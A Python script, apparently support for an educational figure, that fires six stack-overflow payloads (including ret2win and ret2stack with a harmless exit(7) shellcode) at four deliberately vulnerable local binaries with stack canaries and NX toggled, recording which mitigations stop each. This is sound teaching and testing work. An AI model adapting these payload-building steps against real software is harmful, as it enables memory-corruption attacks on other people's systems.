"""Records the outcome of each payload on the four vulnerable builds, so the
figure's byte-level model can be checked against a real gcc-compiled program.
Writes stack-smash-frame.fixture.json. Run from /tmp/b28/smash."""
import json, struct, subprocess
from pathlib import Path

BUILDS = {  # (canary, nx) -> binary
    (False, True): "v_nc_nx", (False, False): "v_nc_xx",
    (True, True): "v_ca_nx", (True, False): "v_ca_xx",
}
# exit(7) shellcode: mov edi,7; mov eax,60; syscall
SHELLCODE = bytes.fromhex("bf07000000b83c0000000f05")

def offsets(binary):
    p = subprocess.run(["setarch","-R",f"./{binary}"], input=b"", capture_output=True)
    line = p.stderr.splitlines()[0].decode()
    kv = dict(x.split("=") for x in line.split())
    return {k: int(v, 16) for k, v in kv.items()}, line

def classify(p):
    out, err, rc = p.stdout, p.stderr, p.returncode
    if b"WIN" in out or rc == 7:
        return "ran_payload_code"   # control transferred to win()
    if rc == -11 or rc == 139:       # SIGSEGV
        return "crash_segv"
    if b"stack smashing detected" in err or rc == -6 or rc == 134:
        return "canary_abort"
    if b"OK" in out and rc == 0:
        return "returned"
    return f"other:{rc}"

def payloads(off):
    buf, ret, win = off["buf"], off["ret"], off["win"]
    to_ret = ret - buf  # 40
    # Each payload is described abstractly so the model builds the same bytes.
    specs = [
        ("short", {"fill": 8}),
        ("fill_to_canary", {"fill": 24}),          # up to but not into canary slot
        ("overwrite_return_junk", {"fill": to_ret, "ret": b"\x41" * 8}),
        ("ret2win", {"fill": to_ret, "ret": struct.pack("<Q", win)}),
        ("ret2stack", {"shellcode": True, "fill": to_ret, "ret": struct.pack("<Q", buf)}),
        ("fill_past_canary_restore_junk_rbp", {"fill": to_ret}),  # overwrites canary+rbp, no new return
    ]
    built = []
    for name, s in specs:
        data = bytearray()
        if s.get("shellcode"):
            data += SHELLCODE
        data += b"\x90" * (s["fill"] - len(data))
        if "ret" in s:
            data += s["ret"]
        built.append((name, bytes(data), s))
    return built

def main():
    cases = []
    off0, _ = offsets("v_nc_nx")
    for name, data, spec in payloads(off0):
        row = {"name": name, "spec": spec, "len": len(data), "outcomes": {}}
        if "ret" in spec:
            spec["ret"] = spec["ret"].hex()
        for (canary, nx), binary in BUILDS.items():
            off, _ = offsets(binary)
            # rebuild payload with this build's addresses (win/buf differ slightly)
            d = bytearray(data)
            if name == "ret2win":
                d[off["ret"] - off["buf"]:] = struct.pack("<Q", off["win"])
            if name == "ret2stack":
                d[off["ret"] - off["buf"]:] = struct.pack("<Q", off["buf"])
            runs = [classify(subprocess.run(["setarch","-R",f"./{binary}"], input=bytes(d), capture_output=True)) for _ in range(3)]
            row["outcomes"][f"canary={canary},nx={nx}"] = max(set(runs), key=runs.count)
        cases.append(row)
    Path("stack-smash-frame.fixture.json").write_text(json.dumps({
        "frame": {"buffer": 16, "pad": 8, "canary": 8, "savedRbp": 8, "return": 8},
        "shellcode": SHELLCODE.hex(), "cases": cases}, indent=1) + "\n")
    for c in cases:
        print(c["name"], c["outcomes"])

main()
